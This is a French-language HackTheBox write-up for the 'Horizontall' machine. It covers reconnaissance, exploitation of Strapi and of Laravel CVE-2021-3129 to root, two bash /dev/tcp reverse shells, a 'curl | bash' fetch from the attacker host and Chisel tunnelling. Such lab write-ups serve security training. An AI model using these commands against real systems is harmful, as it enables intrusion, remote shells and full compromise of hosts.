---
description: >-
  Horizontall HackTheBox Easy Linux machine writeup covering information leakage, Port Forwarding, Strapi CMS exploitation, and Laravel exploitation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Horizontall HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Horizontall" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage
* Port Forwarding
* Strapi CMS Exploitation
* Laravel Exploitation
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (685).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{F8743B9C-78DD-4FED-A991-88B0CB3EC642}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.105 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{4D76E11D-61AB-4CF0-947F-6D4C0CFEDC14}.png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap 22,80:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.105 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{B414F659-A6AD-44CF-97AC-85CBA1DD1DF8}.png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/{88BCB75C-2ABD-4AAC-A7A2-1577D818D959}.png" alt=""><figcaption></figcaption></figure>

## Scan Port 80

<figure><img src="../../../.gitbook/assets/{422E3081-F0F5-4808-9DAF-50872406B7BA}.png" alt=""><figcaption></figcaption></figure>

### Fuzzing Sous-Domaines (gobuster)

Nous lançons ensuite une recherche de sous-domaines avec **Gobuster** :

```bash
gobuster vhost -u http://horizontall.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100
```

Nous trouvons un sous-domaine intéressant : **api-prod.horizontall.htb**.

<figure><img src="../../../.gitbook/assets/{8EA030E8-24C6-480D-A1E6-E4DEDC54DC98}.png" alt=""><figcaption></figcaption></figure>

Nous l'ajoutons à **/etc/hosts**

<figure><img src="../../../.gitbook/assets/{BD88A165-BF3F-437D-9AA3-F4F0E948460C}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{7680AD3B-455B-41F6-979D-9E254C5E5058}.png" alt=""><figcaption></figcaption></figure>

### Fuzzing des Directoires API

Nous effectuons une analyse des répertoires accessibles sur le sous-domaine API :

```
gobuster dir -u http://api-prod.horizontall.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Nous trouvons :

* admin
* users
* reviews

<figure><img src="../../../.gitbook/assets/{0CA1320A-12DE-497C-A944-4E0E8E4FC0C6}.png" alt=""><figcaption></figcaption></figure>

```bash
gobuster dir -u http://api-prod.horizontall.htb/Users/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

### Exploitation du CMS Strapi (RCE)

Nous recherchons une vulnérabilité pour Strapi avec **searchsploit** :

```
searchsploit -m multiple/webapps/50239.py
```

<figure><img src="../../../.gitbook/assets/{35D7BA0B-9172-4F74-B29D-74CA16E134E7}.png" alt=""><figcaption></figcaption></figure>

Nous utilisons l'exploit :

```bash
python3 50239.py http://api-prod.horizontall.htb
```

<figure><img src="../../../.gitbook/assets/{53021833-6E72-4A79-A8E6-2F19495ACFBD}.png" alt=""><figcaption></figcaption></figure>

Cela nous fournit des identifiants administrateur

{% code overflow="wrap" %}
```javascript
[+] Your email is: admin@horizontall.htb
[+] Your new credentials are: admin:SuperStrongPassword1 
[+] Your authenticated JSON Web Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MywiaXNBZG1pbiI6dHJ1ZSwiaWF0IjoxNzQwNjk2NzU1LCJleHAiOjE3NDMyODg3NTV9.WMksWcYjinav1IGH6KHOU0tleELdaY2Wmy2-WufxGm0
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{8742055F-D2C6-4EB1-93AC-AB361FE38CD5}.png" alt=""><figcaption></figcaption></figure>

Nous récupérons un hash de mot de passe de l'user qui vient d'être créer :

* admin
* $2a$10$y5rS5PnHngnev02rnXIpF.a26DYsqCeSvPrLkKU1Go1Wp4.LTUhj6

<figure><img src="../../../.gitbook/assets/{50627C1F-1605-4281-B461-EB4F33924607}.png" alt=""><figcaption></figcaption></figure>

### Obtention d'un Shell Inversé

Nous créons un **index.html** contenant un payload de reverse shell :

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.75/443 0>&1
```

Nous lançons un serveur web :

```bash
python3 -m http.server 80
```

Nous ouvrons une connexion d'écoute :

```bash
nc -nlvp 443
```

Puis nous exécutons le payload sur la cible :

```bash
curl http://10.10.14.75:80 | bash
```

<figure><img src="../../../.gitbook/assets/image (686).png" alt=""><figcaption></figcaption></figure>

#### Nous stabilisons notre shell :

```bash
script /dev/null -c bash
#contrôle Z


reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (687).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

Nous avons ensuite listé les ports ouverts sur la machine cible pour vérifier la présence du port 8000 :

```bash
netstat -tuln
```

<figure><img src="../../../.gitbook/assets/image (681).png" alt=""><figcaption></figcaption></figure>

Puis, nous avons utilisé `curl` pour tester l'accès au service sur le port 8000 :

```bash
curl 127.0.0.1:8000
```

Nous avons alors observé la présence du CMS Laravel.

<figure><img src="../../../.gitbook/assets/image (682).png" alt=""><figcaption></figcaption></figure>

### Port Forwarding chisel port 8000

Nous avons d'abord compilé Chisel sur notre machine locale :

{% embed url="https://github.com/jpillora/chisel" %}

Ensuite, nous avons transféré l'exécutable Chisel vers la machine victime via un serveur HTTP Python3

```bash
go build -ldflags "-s -w" .
upx chisel
```

<figure><img src="../../../.gitbook/assets/image (683).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous avons transféré l'exécutable Chisel vers la machine victime via un serveur HTTP Python3

```bash
python3 -m http.server 8080
wget http://10.10.14.75:8080/chisel
```

<figure><img src="../../../.gitbook/assets/image (684).png" alt=""><figcaption></figcaption></figure>

Sur notre machine, nous avons démarré le serveur Chisel :

```bash
./chisel server -p 9000 -reverse
```

Puis, sur la machine victime, nous avons configuré le client Chisel pour rediriger le port 8000 vers notre machine locale :

```bash
./chisel client 10.10.14.75:9000 R:8000:127.0.0.1:8000
```

<figure><img src="../../../.gitbook/assets/{B6238774-9C13-4390-9F5B-45510B38D907}.png" alt=""><figcaption></figcaption></figure>

## Exploitation de Laravel CMS (CVE-2021-3129)

{% embed url="https://github.com/0x0d3ad/CVE-2021-3129" %}

<figure><img src="../../../.gitbook/assets/image (678).png" alt=""><figcaption></figcaption></figure>

#### Exécution de commandes arbitraires

Nous exploitons la vulnérabilité CVE-2021-3129 pour exécuter des commandes arbitraires sur le serveur. Tout d'abord, nous testons l'exécution en lançant la commande `id` :

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'id'
```

La sortie confirme que nous avons les privilèges root.

<figure><img src="../../../.gitbook/assets/{55509709-B678-488F-B911-350B40351CAE}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

Une fois l'accès confirmé, nous récupérons le flag en lisant le fichier `/root/root.txt` :

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'cat /root/root.txt'
```

### Obtention d'un accès interactif (Reverse Shell)

Pour obtenir un shell interactif, nous configurons un listener sur le port 443 :

```bash
nc -nvlp 443
```

Ensuite, nous exécutons une reverse shell sur la cible en utilisant l'exploit :

{% code overflow="wrap" %}
```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'bash -c "bash -i >&/dev/tcp/10.10.14.75/443 0>&1"'
```
{% endcode %}

Nous obtenons alors un accès root sur la machine cible.

<figure><img src="../../../.gitbook/assets/{7D8A6B14-4811-4503-AB7E-6CCAA2692F23}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (679).png" alt="" width="541"><figcaption></figcaption></figure>
